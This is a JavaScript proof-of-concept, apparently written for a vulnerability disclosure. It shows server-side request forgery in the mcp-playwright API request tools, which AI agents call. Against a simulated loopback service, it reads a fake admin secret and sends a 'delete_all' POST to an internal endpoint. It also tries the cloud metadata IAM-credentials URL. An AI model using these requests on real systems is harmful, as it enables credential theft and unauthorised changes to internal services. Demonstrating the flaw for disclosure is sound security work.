// PoC: SSRF (CWE-918) in executeautomation/mcp-playwright API request tools.
// Drives the target's OWN compiled GetRequestTool/PostRequestTool (dist/tools/api/requests.js)
// against a loopback "internal-only" service. No URL validation exists in the target.
import http from 'node:http';
import { request as pwRequest } from 'playwright';
import { GetRequestTool, PostRequestTool } from './dist/tools/api/requests.js';

const SECRET = "INTERNAL-ADMIN-TOKEN-7b91: db_root_password=hunter2 (simulated 127.0.0.1 admin API)";

function startInternal() {
  return new Promise((resolve) => {
    const srv = http.createServer((req, res) => {
      let body = '';
      req.on('data', c => body += c);
      req.on('end', () => {
        if (req.method === 'POST') {
          res.writeHead(200, {'Content-Type':'text/plain'});
          res.end(`internal POST ok; received=${body}; ${SECRET}`);
        } else {
          res.writeHead(200, {'Content-Type':'text/plain'});
          res.end(SECRET);
        }
      });
    });
    srv.listen(0, '127.0.0.1', () => resolve({srv, port: srv.address().port}));
  });
}

const out = { finding: "EPI-EXT-PW-SSRF-001", target: "executeautomation/mcp-playwright :: src/tools/api/requests.ts" };
const { srv, port } = await startInternal();
const apiContext = await pwRequest.newContext(); // no browser binary required
const ctx = { apiContext, server: { notification(){} } };

// Scenario A: GET loopback internal service
{
  const url = `http://127.0.0.1:${port}/admin/secrets`;
  const tool = new GetRequestTool(ctx.server);
  const resp = await tool.execute({ url }, ctx);
  const text = resp.content.map(c => c.text).join("\n");
  out.scenario_get = { url, isError: !!resp.isError, response: text, ssrf_reached_internal: text.includes(SECRET) };
}

// Scenario B: GET cloud-metadata-style link-local address (no request even attempts to block it)
{
  // We can't reach a real 169.254.169.254 here, but we prove the tool ATTEMPTS it
  // (no allow/deny list). A connection error != a security control.
  const url = `http://169.254.169.254/latest/meta-data/iam/security-credentials/`;
  const tool = new GetRequestTool(ctx.server);
  const resp = await tool.execute({ url }, ctx);
  const text = resp.content.map(c => c.text).join("\n");
  out.scenario_metadata_attempt = { url, blocked_by_target: false, note: "target forwards the request with no SSRF guard; only network reachability stops it", response_excerpt: text.slice(0,200) };
}

// Scenario C: POST to internal service (state-changing SSRF)
{
  const url = `http://127.0.0.1:${port}/admin/rotate-keys`;
  const tool = new PostRequestTool(ctx.server);
  const resp = await tool.execute({ url, value: '{"action":"delete_all"}' }, ctx);
  const text = resp.content.map(c => c.text).join("\n");
  out.scenario_post = { url, isError: !!resp.isError, response: text, ssrf_reached_internal: text.includes(SECRET) };
}

out.verdict = (out.scenario_get.ssrf_reached_internal && out.scenario_post.ssrf_reached_internal) ? "VULNERABLE" : "not-reproduced";
console.log(JSON.stringify(out, null, 2));
await apiContext.dispose();
srv.close();
